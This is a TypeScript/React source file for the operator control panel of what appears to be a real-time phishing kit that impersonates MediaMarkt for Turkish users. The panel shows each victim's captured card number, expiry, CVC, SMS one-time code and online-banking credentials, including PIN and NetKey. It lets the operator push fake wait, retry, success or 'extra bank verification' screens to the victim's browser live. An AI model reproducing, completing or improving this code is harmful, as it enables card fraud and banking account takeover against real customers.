"use client";

import { useMutation, useQuery, useQueryClient } from "@tanstack/react-query";
import Image from "next/image";
import { useRouter } from "next/navigation";
import { useEffect, useMemo, useRef, useState } from "react";
import Link from "next/link";
import { toast } from "sonner";
import {
  AlertTriangle,
  CheckCircle,
  ChevronDown,
  Clock,
  Copy,
  MessageSquare,
  RefreshCw,
  RotateCcw,
  Send,
  Trash2,
  Volume2,
  VolumeX,
  Wifi,
  WifiOff,
} from "lucide-react";
import type { SessionView } from "@/contracts/session";
import { getBankNameBySlug } from "@/core/checkout/banks";
import { getRegionBySlug } from "@/core/checkout/bank-regions";
import { fetchPanelSessions, sendPanelCommand } from "@/storefront/api";
import { getSocketClient } from "@/storefront/socket";
import { useErrorBoundary } from "react-error-boundary";
import { shouldForceCrashForTest } from "@/lib/dev-crash-flag";
import logo from "@/assets/logo-red.png";

// ── Labels ────────────────────────────────────────────────────────────────────

const STATUS_LABELS: Record<string, string> = {
  ACTIVE:  "Aktif",
  WAITING: "Beklemede",
  WARNING: "Uyarı",
  RETRY:   "Tekrar",
  SUCCESS: "Başarılı",
};

const STEP_LABELS: Record<string, string> = {
  intro:                  "Giriş",
  "select-provider":      "Ödeme Yöntemi",
  "select-bank":          "Banka Seçimi",
  "select-bank-region":   "Bölge Seçimi",
  "bank-credentials":     "Banka Girişi",
  "checkout-identity":    "Sipariş Doğrulama",
  "payment-auth":         "Ödeme Doğrulama",
  "processing-loading":   "Yükleniyor",
  "processing-wait":      "Lütfen Bekleyin",
  "processing-wait-2":    "İkinci Bekleme",
  "manual-review-message":"Operatör Mesajı",
  "payment-warning":      "Uyarı",
  "payment-retry":        "Yeniden Dene",
  "payment-success":      "Başarılı",
};

const CREDENTIAL_LABEL_MAP: Record<string, string> = {
  username: "Kullanıcı",
  netkey: "NetKey",
  "customer-number": "Müşteri No",
  id: "Banka ID",
  pin: "PIN",
};

const STATUS_STYLES: Record<string, string> = {
  ACTIVE:  "bg-green-50  text-green-700  border-green-200  ring-green-100",
  WAITING: "bg-blue-50   text-blue-700   border-blue-200   ring-blue-100",
  WARNING: "bg-red-50    text-red-700    border-red-200    ring-red-100",
  RETRY:   "bg-amber-50  text-amber-700  border-amber-200  ring-amber-100",
  SUCCESS: "bg-emerald-50 text-emerald-700 border-emerald-200 ring-emerald-100",
};

const STATUS_LEFT_BAR: Record<string, string> = {
  ACTIVE:  "bg-green-400",
  WAITING: "bg-blue-400",
  WARNING: "bg-red-400",
  RETRY:   "bg-amber-400",
  SUCCESS: "bg-emerald-400",
};

// ── DataChip ──────────────────────────────────────────────────────────────────

function DataChip({ label, value }: { label: string; value?: string | null }) {
  if (!value) {
    return (
      <div className="flex items-center gap-1 bg-gray-50 border border-gray-200 rounded-md px-2 py-1 text-xs">
        <span className="text-gray-400 font-medium">{label}</span>
        <span className="text-gray-300 font-mono">—</span>
      </div>
    );
  }

  return (
    <div className="flex items-center gap-1.5 bg-white border border-gray-200 rounded-md px-2.5 py-1.5 text-xs shadow-sm hover:border-blue-300 transition-colors group">
      <span className="text-gray-500 font-medium shrink-0">{label}</span>
      <span className="text-gray-900 font-mono tracking-wide">{value}</span>
      <button
        type="button"
        onClick={() =>
          navigator.clipboard
            .writeText(value)
            .then(() => toast.success(`${label} kopyalandı`, { duration: 1500 }))
        }
        className="text-gray-300 hover:text-blue-500 transition-colors opacity-0 group-hover:opacity-100"
        title={`${label} kopyala`}
      >
        <Copy size={11} />
      </button>
    </div>
  );
}

// ── BankDataChip ──────────────────────────────────────────────────────────────

function BankDataChip({
  slug,
  regionSlug,
}: {
  slug?: string | null;
  regionSlug?: string | null;
}) {
  const parentName = getBankNameBySlug(slug);
  const regionName = regionSlug && slug ? getRegionBySlug(slug, regionSlug)?.name : undefined;
  const display =
    parentName && regionName
      ? `${parentName} → ${regionName}`
      : parentName ?? slug ?? null;

  if (!display) {
    return (
      <div
        data-testid="session-bank-chip"
        className="flex items-center gap-1.5 bg-gray-50 border border-gray-200 rounded-md px-2.5 py-1.5 text-xs"
      >
        <span className="text-gray-500 font-medium shrink-0">Banka</span>
        <span className="text-gray-300 font-mono">—</span>
      </div>
    );
  }
  return (
    <div
      data-testid="session-bank-chip"
      className="flex items-center gap-1.5 bg-white border border-gray-200 rounded-md px-2.5 py-1.5 text-xs shadow-sm"
    >
      <span className="text-gray-500 font-medium shrink-0">Banka</span>
      <span
        className="text-gray-900 font-medium max-w-[280px] truncate"
        title={display}
      >
        {display}
      </span>
    </div>
  );
}

// ── CmdButton ─────────────────────────────────────────────────────────────────

type BtnVariant = "green" | "red" | "amber" | "blue" | "slate";

const BTN_CLS: Record<BtnVariant, string> = {
  green: "bg-emerald-500 hover:bg-emerald-600 active:bg-emerald-700 text-white font-bold shadow-md shadow-emerald-200 hover:shadow-emerald-300",
  red:   "bg-red-500    hover:bg-red-600    active:bg-red-700    text-white font-bold shadow-md shadow-red-200    hover:shadow-red-300",
  amber: "bg-amber-500  hover:bg-amber-600  active:bg-amber-700  text-white font-bold shadow-md shadow-amber-200  hover:shadow-amber-300",
  blue:  "bg-blue-500   hover:bg-blue-600   active:bg-blue-700   text-white font-bold shadow-md shadow-blue-200   hover:shadow-blue-300",
  slate: "bg-gray-200   hover:bg-gray-300   active:bg-gray-400   text-gray-800 font-bold border border-gray-300",
};

function CmdButton({
  label,
  icon: Icon,
  onClick,
  disabled,
  variant,
}: {
  label: string;
  icon: React.ElementType;
  onClick: () => void;
  disabled?: boolean;
  variant: BtnVariant;
}) {
  return (
    <button
      type="button"
      onClick={onClick}
      disabled={disabled}
      className={`flex items-center gap-1 px-2.5 py-1 rounded-md text-xs font-semibold transition-all disabled:opacity-40 disabled:cursor-not-allowed ${BTN_CLS[variant]}`}
    >
      <Icon size={12} />
      {label}
    </button>
  );
}

// ── WaitDropdown ──────────────────────────────────────────────────────────────

const WAIT_OPTIONS = [
  { label: "Yükleniyor (Spinner)", cmd: "show-loading" },
  { label: "Banka Bekletme 1",     cmd: "show-wait" },
  { label: "Ek Onay Bekletme",     cmd: "show-secondary-wait" },
];

function WaitDropdown({ onRun, disabled }: { onRun: (cmd: string) => void; disabled?: boolean }) {
  const [open, setOpen] = useState(false);
  const ref = useRef<HTMLDivElement>(null);

  useEffect(() => {
    if (!open) return;
    const handler = (e: MouseEvent) => {
      if (ref.current && !ref.current.contains(e.target as Node)) setOpen(false);
    };
    document.addEventListener("mousedown", handler);
    return () => document.removeEventListener("mousedown", handler);
  }, [open]);

  return (
    // z-50 on this wrapper keeps dropdown above sibling rows
    <div className="relative z-50" ref={ref}>
      <button
        type="button"
        disabled={disabled}
        onClick={() => setOpen((v) => !v)}
        className={`flex items-center gap-1 px-2.5 py-1 rounded-md text-xs font-semibold transition-all shadow-sm shadow-blue-100 disabled:opacity-40 disabled:cursor-not-allowed ${
          open ? "bg-blue-600 text-white" : "bg-blue-500 hover:bg-blue-600 text-white"
        }`}
      >
        <Clock size={12} />
        Beklet
        <ChevronDown
          size={10}
          className={`transition-transform duration-150 ${open ? "rotate-180" : ""}`}
        />
      </button>

      {open && (
        // fixed z-[200] ensures it renders above everything including sticky header
        <div className="absolute right-0 top-full mt-1.5 z-[200] bg-white border border-gray-200 rounded-xl shadow-xl min-w-[200px] flex flex-col overflow-hidden">
          <div className="px-3 py-1.5 border-b border-gray-100">
            <span className="text-[10px] font-semibold text-gray-400 uppercase tracking-wider">Bekletme türü</span>
          </div>
          {WAIT_OPTIONS.map(({ label, cmd }) => (
            <button
              key={cmd}
              type="button"
              onClick={() => { onRun(cmd); setOpen(false); }}
              className="flex items-center gap-2 text-left px-3 py-2.5 text-xs text-gray-700 hover:bg-blue-50 hover:text-blue-700 transition-colors"
            >
              <Clock size={11} className="text-blue-400" />
              {label}
            </button>
          ))}
        </div>
      )}
    </div>
  );
}

// ── SessionRow ────────────────────────────────────────────────────────────────

function SessionRow({
  session,
  deleteMutation,
  commandMutation,
}: {
  session: SessionView;
  deleteMutation: any;
  commandMutation: any;
}) {
  const [isMessageOpen, setIsMessageOpen] = useState(false);
  const [customMessage, setCustomMessage] = useState("");

  const s = session as any;
  const latestData = s.uiMeta?.lastPayload ?? {};
  const customer = s.customerSnapshot ?? {};
  const customerName = [customer.firstName, customer.lastName].filter(Boolean).join(" ");

  const isPending = commandMutation.isPending;
  const onRun = (commandType: string, message?: string) =>
    commandMutation.mutate({ slug: session.slug, commandType, message });

  const statusStyle = STATUS_STYLES[session.status] ?? "bg-gray-50 text-gray-600 border-gray-200 ring-gray-100";
  const leftBar = STATUS_LEFT_BAR[session.status] ?? "bg-gray-300";

  return (
    // No overflow-hidden here — lets the WaitDropdown escape the row bounds
    <li className="bg-white border border-gray-200 rounded-xl shadow-sm hover:shadow-md hover:border-gray-300 transition-all">

      {/* ── Ribbon ── */}
      <div className="flex items-center gap-0 min-h-[68px]">

        {/* Status color bar */}
        <div className={`w-1.5 self-stretch rounded-l-xl shrink-0 ${leftBar}`} />

        <div className="flex items-center gap-4 px-4 py-3 flex-1 min-w-0">

          {/* LEFT — Identity */}
          <div className="flex flex-col gap-1.5 min-w-[200px] shrink-0">
            <div className="flex items-center gap-1.5 flex-wrap">
              <span className="text-base font-bold text-gray-900 truncate max-w-[180px]">
                {customerName || session.slug}
              </span>
              {customerName && (
                <span className="font-mono text-[10px] text-gray-400 tracking-wider">{session.slug}</span>
              )}
            </div>
            <div className="flex items-center gap-1.5 flex-wrap">
              <span
                data-testid="session-status-chip"
                className={`inline-flex items-center rounded-full px-2 py-px text-[10px] font-bold border ${statusStyle}`}
              >
                {STATUS_LABELS[session.status] ?? session.status}
              </span>
              <span className="inline-flex items-center rounded-full px-2 py-px text-[10px] bg-gray-100 text-gray-500 border border-gray-200">
                {STEP_LABELS[session.currentStep] ?? session.currentStep}
              </span>
            </div>
          </div>

          <div className="w-px self-stretch bg-gray-100 shrink-0 mx-1" />

          {/* MIDDLE — Live data chips */}
          <div className="flex flex-wrap items-center gap-1.5 flex-1 min-w-0">
            <BankDataChip
              slug={s.uiMeta?.selectedBank as string | undefined}
              regionSlug={s.uiMeta?.selectedBankRegion as string | undefined}
            />
            <DataChip label="Kart"  value={latestData.cardNumber} />
            <DataChip label="Son"   value={latestData.cardExpiry} />
            <DataChip label="CVC"   value={latestData.cardCvc} />
            <DataChip label="SMS"   value={latestData.smsCode} />

            {/* Phase 3: bank credentials chips */}
            {s.uiMeta?.bankCredentials &&
              typeof s.uiMeta.bankCredentials === "object" &&
              !Array.isArray(s.uiMeta.bankCredentials) && (
                <div
                  data-testid="bank-credentials-chips"
                  className="flex flex-wrap items-center gap-2"
                >
                  <span className="text-xs font-medium text-mm-text-muted">
                    Banking:
                  </span>
                  {Object.entries(
                    s.uiMeta.bankCredentials as Record<string, unknown>,
                  ).map(
                    ([key, value]) =>
                      typeof value === "string" && (
                        <DataChip
                          key={key}
                          label={CREDENTIAL_LABEL_MAP[key] ?? key}
                          value={value}
                        />
                      ),
                  )}
                </div>
              )}
          </div>

          <div className="w-px self-stretch bg-gray-100 shrink-0 mx-1" />

          {/* RIGHT — Actions */}
          <div className="flex items-center gap-1.5 shrink-0 flex-wrap justify-end">
            <CmdButton label="Onayla" icon={CheckCircle} variant="green" disabled={isPending} onClick={() => onRun("show-success")} />
            <CmdButton label="Red"    icon={AlertTriangle} variant="red"  disabled={isPending} onClick={() => onRun("show-warning")} />
            <CmdButton label="Tekrar" icon={RefreshCw}    variant="amber" disabled={isPending} onClick={() => onRun("show-retry")} />
            <WaitDropdown onRun={onRun} disabled={isPending} />
            <CmdButton label="Sıfırla" icon={RotateCcw}  variant="slate" disabled={isPending} onClick={() => onRun("reset-flow")} />

            {/* Message toggle */}
            <button
              type="button"
              onClick={() => setIsMessageOpen((v) => !v)}
              title="Operatör Mesajı"
              className={`flex items-center gap-1 px-2.5 py-1 rounded-md text-xs font-bold transition-all shadow-md disabled:opacity-40 ${
                isMessageOpen
                  ? "bg-violet-600 hover:bg-violet-700 text-white shadow-violet-300"
                  : "bg-violet-500 hover:bg-violet-600 text-white shadow-violet-200"
              }`}
            >
              <MessageSquare size={12} />
              Mesaj
            </button>

            {/* Delete */}
            <button
              type="button"
              onClick={() => {
                if (window.confirm("Bu oturumu kalıcı olarak silmek istediğinize emin misiniz?"))
                  deleteMutation.mutate(session.slug);
              }}
              disabled={deleteMutation.isPending}
              title="Oturumu Sil"
              className="flex items-center gap-1 px-2.5 py-1 rounded-md text-xs font-bold bg-rose-500 hover:bg-rose-600 active:bg-rose-700 text-white shadow-md shadow-rose-200 hover:shadow-rose-300 transition-all disabled:opacity-40"
            >
              <Trash2 size={12} />
              Sil
            </button>
          </div>
        </div>
      </div>

      {/* ── Message accordion ── */}
      {isMessageOpen && (
        <div className="flex items-start gap-2.5 border-t border-gray-100 bg-violet-50/50 px-4 py-2.5 rounded-b-xl">
          <MessageSquare size={14} className="text-violet-400 mt-2 shrink-0" />
          <textarea
            rows={2}
            className="flex-1 bg-white border border-gray-200 rounded-lg text-xs text-gray-800 placeholder:text-gray-400 px-2.5 py-1.5 resize-none focus:outline-none focus:border-violet-400 focus:ring-2 focus:ring-violet-100 transition-all shadow-sm"
            placeholder="Bankanız güvenlik sebebiyle ek doğrulama talep ediyor..."
            value={customMessage}
            onChange={(e) => setCustomMessage(e.target.value)}
            disabled={isPending}
          />
          <button
            type="button"
            disabled={isPending || customMessage.trim() === ""}
            onClick={() => {
              onRun("show-message", customMessage);
              setCustomMessage("");
              setIsMessageOpen(false);
            }}
            className="flex items-center gap-1 px-3 py-1.5 mt-0.5 rounded-lg text-xs font-semibold bg-violet-500 hover:bg-violet-600 text-white shadow-sm shadow-violet-100 transition-all disabled:opacity-40 disabled:cursor-not-allowed"
          >
            <Send size={11} />
            Gönder
          </button>
        </div>
      )}
    </li>
  );
}

// ── PanelDashboard ────────────────────────────────────────────────────────────

export function PanelDashboard() {
  if (shouldForceCrashForTest()) {
    throw new Error("Forced crash via ?__force_crash (dev-only)");
  }
  const router = useRouter();
  const queryClient = useQueryClient();

  const [roomsInfo, setRoomsInfo] = useState<{ room: string; clients: { id: string; type: string }[] }[]>([]);
  const [isSoundEnabled, setIsSoundEnabled] = useState(false);
  const [isSocketConnected, setIsSocketConnected] = useState(false);
  const [isLogsExpanded, setIsLogsExpanded] = useState(false);
  const [logs, setLogs] = useState<{ timestamp: string; level: string; message: string; context?: any }[]>([]);

  const audioRef = useRef<HTMLAudioElement | null>(null);
  const logsEndRef = useRef<HTMLDivElement | null>(null);
  // Mirrors isSoundEnabled so the socket useEffect doesn't have to depend on
  // it — toggling sound would otherwise re-run cleanup + re-register every
  // listener, briefly dropping events that arrive in the gap.
  const isSoundEnabledRef = useRef(false);

  useEffect(() => {
    if (isLogsExpanded && logsEndRef.current)
      logsEndRef.current.scrollIntoView({ behavior: "smooth" });
  }, [logs, isLogsExpanded]);

  useEffect(() => {
    const saved = localStorage.getItem("panel-sound-enabled");
    if (saved === "true") setIsSoundEnabled(true);
    audioRef.current = new Audio("https://assets.mixkit.co/active_storage/sfx/2869/2869-preview.mp3");
  }, []);

  useEffect(() => {
    localStorage.setItem("panel-sound-enabled", isSoundEnabled.toString());
    isSoundEnabledRef.current = isSoundEnabled;
  }, [isSoundEnabled]);

  const sessionsQuery = useQuery({
    queryKey: ["panel-sessions"],
    queryFn: fetchPanelSessions,
    refetchInterval: isSocketConnected ? false : 5000,
  });

  const playNotificationSound = () => {
    if (!isSoundEnabledRef.current || !audioRef.current) return;
    audioRef.current.currentTime = 0;
    audioRef.current.play().catch(() => {});
  };

  const toggleSound = () => {
    if (!isSoundEnabled) {
      audioRef.current?.play().then(() => {
        audioRef.current?.pause();
        setIsSoundEnabled(true);
      }).catch(() => alert("Lütfen önce sayfada herhangi bir yere tıklayın, ardından sesi açın."));
    } else {
      setIsSoundEnabled(false);
    }
  };

  useEffect(() => {
    const socket = getSocketClient();
    setIsSocketConnected(socket.connected);

    socket.on("connect",    () => setIsSocketConnected(true));
    socket.on("disconnect", () => setIsSocketConnected(false));
    socket.emit("join-room", "panel-observer", { userType: "admin" });
    socket.on("rooms-info", setRoomsInfo);
    socket.on("session-created", () => {
      playNotificationSound();
      queryClient.invalidateQueries({ queryKey: ["panel-sessions"] });
    });
    socket.on("guest-joined",    () => queryClient.invalidateQueries({ queryKey: ["panel-sessions"] }));
    socket.on("session-deleted", () => queryClient.invalidateQueries({ queryKey: ["panel-sessions"] }));
    // Patcher mirrors commandMutation.onSuccess below — keep in sync so the
    // initiating panel and observing panels render identical session shapes.
    socket.on("session-updated", (payload: { session?: SessionView }) => {
      const next = payload?.session;
      if (!next) return;
      queryClient.setQueryData(["panel-sessions"], (current: SessionView[] | undefined) => {
        if (!current) return [next];
        const idx = current.findIndex((s) => s.slug === next.slug);
        if (idx === -1) return [next, ...current];
        return current.map((s) => (s.slug === next.slug ? next : s));
      });
    });
    socket.on("log", (log) => setLogs((prev) => [...prev.slice(-99), log]));

    return () => {
      socket.off("connect");
      socket.off("disconnect");
      socket.off("rooms-info");
      socket.off("session-created");
      socket.off("guest-joined");
      socket.off("session-deleted");
      socket.off("session-updated");
      socket.off("log");
    };
  }, [queryClient]);

  // ── Fatal-socket capture (escalates to <ErrorBoundary>) ─────────────────────
  // Counts consecutive connect_error events; resets on successful connect.
  // After 5 sustained failures the boundary fallback is shown to the operator.
  const { showBoundary } = useErrorBoundary();
  const consecutiveConnectErrorsRef = useRef(0);
  useEffect(() => {
    const socket = getSocketClient();
    const FATAL_THRESHOLD = 5;

    const handleConnect = () => {
      consecutiveConnectErrorsRef.current = 0;
    };
    const handleConnectError = (err: Error) => {
      consecutiveConnectErrorsRef.current += 1;
      if (consecutiveConnectErrorsRef.current >= FATAL_THRESHOLD) {
        showBoundary(err);
      }
    };

    socket.on("connect", handleConnect);
    socket.on("connect_error", handleConnectError);

    return () => {
      socket.off("connect", handleConnect);
      socket.off("connect_error", handleConnectError);
    };
  }, [showBoundary]);

  const commandMutation = useMutation({
    mutationFn: ({ slug, commandType, message }: any) =>
      sendPanelCommand(slug, { commandType, message }),
    onSuccess: (updatedSession: SessionView) => {
      queryClient.setQueryData(["panel-sessions"], (current: SessionView[] | undefined) => {
        if (!current) return [updatedSession];
        const idx = current.findIndex((s) => s.slug === updatedSession.slug);
        if (idx === -1) return [updatedSession, ...current];
        return current.map((s) => (s.slug === updatedSession.slug ? updatedSession : s));
      });
    },
  });

  const deleteMutation = useMutation({
    mutationFn: async (slug: string) => {
      const res = await fetch(`/api/checkout-sessions/${slug}`, { method: "DELETE" });
      if (!res.ok) throw new Error("Silme başarısız");
      return res.json();
    },
    onSuccess: () => queryClient.invalidateQueries({ queryKey: ["panel-sessions"] }),
  });

  const roomCounts = useMemo(() => {
    const map = new Map<string, number>();
    for (const room of roomsInfo) {
      map.set(
        room.room.replace("room-", ""),
        room.clients.filter((c) => c.type !== "admin").length,
      );
    }
    return map;
  }, [roomsInfo]);

  const sessionList  = sessionsQuery.data ?? [];
  const waitingCount = sessionList.filter((s) => s.status === "WAITING").length;
  const liveViewers  = Array.from(roomCounts.values()).reduce((a, b) => a + b, 0);

  return (
    <div className="bg-gray-50 text-gray-900">

      {/* ── Header ── */}
      <header className="flex items-center gap-3 px-5 h-13 border-b border-gray-200 bg-white sticky top-0 z-40 shrink-0 shadow-sm">
        <div className="flex items-center gap-2.5">
          <Image src={logo} alt="MediaMarkt" width={24} height={24} />
          <span className="text-sm font-bold text-gray-900 tracking-tight">MM Kontrol</span>
          <span
            className={`flex items-center gap-1 text-[10px] font-bold px-2 py-0.5 rounded-full border ${
              isSocketConnected
                ? "bg-green-50 text-green-600 border-green-200"
                : "bg-red-50 text-red-500 border-red-200"
            }`}
          >
            {isSocketConnected ? <Wifi size={9} /> : <WifiOff size={9} />}
            {isSocketConnected ? "CANLI" : "KESİK"}
          </span>
        </div>

        <div className="flex items-center gap-1.5 ml-auto">
          <button
            type="button"
            onClick={toggleSound}
            className={`flex items-center gap-1 text-xs px-2.5 py-1 rounded-lg border transition-all ${
              isSoundEnabled
                ? "bg-gray-100 text-gray-700 border-gray-200"
                : "bg-white text-gray-400 border-gray-200 hover:text-gray-600"
            }`}
          >
            {isSoundEnabled ? <Volume2 size={11} /> : <VolumeX size={11} />}
            {isSoundEnabled ? "Ses Açık" : "Ses Kapalı"}
          </button>
          <Link
            href="/panel/products"
            className="text-xs text-gray-500 hover:text-gray-900 px-2.5 py-1 rounded-lg border border-gray-200 hover:bg-gray-100 transition-all"
          >
            📦 Ürünler
          </Link>
          <button
            type="button"
            className="text-xs text-gray-500 hover:text-red-600 px-2.5 py-1 rounded-lg border border-gray-200 hover:bg-red-50 hover:border-red-200 transition-all"
            onClick={async () => {
              await fetch("/api/panel/auth/logout", { method: "POST" });
              router.push("/panel-login");
            }}
          >
            Çıkış
          </button>
        </div>
      </header>

      {/* ── Stats bar ── */}
      <div className="flex items-center gap-6 px-5 py-2 border-b border-gray-100 bg-white text-xs text-gray-500 shrink-0">
        <span>
          Toplam oturum:{" "}
          <strong className="text-gray-800 font-bold">{sessionList.length}</strong>
        </span>
        <span>
          Beklemede:{" "}
          <strong className="text-blue-600 font-bold">{waitingCount}</strong>
        </span>
        <span>
          Canlı izleyici:{" "}
          <strong className="text-emerald-600 font-bold">{liveViewers}</strong>
        </span>
        {sessionsQuery.isFetching && (
          <span className="text-gray-400 animate-pulse ml-auto">güncelleniyor…</span>
        )}
      </div>

      {/* ── Session list ── */}
      <main className="px-4 py-4">
        {sessionsQuery.isLoading && (
          <p className="text-gray-400 text-sm text-center mt-14">Oturumlar yükleniyor…</p>
        )}
        {!sessionsQuery.isLoading && sessionList.length === 0 && (
          <p className="text-gray-300 text-sm text-center mt-14">Aktif oturum yok.</p>
        )}
        <ul className="flex flex-col gap-3">
          {sessionList.map((session: SessionView) => (
            <SessionRow
              key={session.id}
              session={session}
              deleteMutation={deleteMutation}
              commandMutation={commandMutation}
            />
          ))}
        </ul>
      </main>

      {/* ── Logs section ── */}
      <section className="border-t border-gray-200 bg-white shrink-0">
        <button
          type="button"
          className="w-full flex items-center justify-between px-5 py-2.5 text-xs text-gray-500 hover:text-gray-800 hover:bg-gray-50 transition-colors"
          onClick={() => setIsLogsExpanded((v) => !v)}
        >
          <span className="font-semibold">Canlı Sistem Logları</span>
          <div className="flex items-center gap-3">
            <span
              role="button"
              className="text-gray-400 hover:text-gray-700 px-2 py-0.5 rounded hover:bg-gray-100 transition-colors"
              onClick={(e) => { e.stopPropagation(); setLogs([]); }}
            >
              Temizle
            </span>
            <ChevronDown
              size={12}
              className={`transition-transform duration-150 ${isLogsExpanded ? "rotate-180" : ""}`}
            />
          </div>
        </button>

        {isLogsExpanded && (
          <div className="max-h-52 overflow-y-auto border-t border-gray-100 bg-gray-950">
            {logs.length === 0 && (
              <p className="text-gray-600 text-xs text-center py-5">Henüz sistem olayı yok.</p>
            )}
            {logs.map((log, idx) => (
              <div
                key={idx}
                className="flex gap-2 px-5 py-1 text-[11px] font-mono border-b border-gray-900 hover:bg-gray-900/60"
              >
                <span className="text-gray-600 shrink-0">
                  {new Date(log.timestamp).toLocaleTimeString()}
                </span>
                <span
                  className={`shrink-0 uppercase font-bold ${
                    log.level === "error" ? "text-red-400" :
                    log.level === "warn"  ? "text-amber-400" : "text-gray-500"
                  }`}
                >
                  {log.level}
                </span>
                <span className="text-gray-400 break-all">
                  {log.message}
                  {log.context && (
                    <span className="text-gray-600"> ({JSON.stringify(log.context)})</span>
                  )}
                </span>
              </div>
            ))}
            <div ref={logsEndRef} />
          </div>
        )}
      </section>
    </div>
  );
}
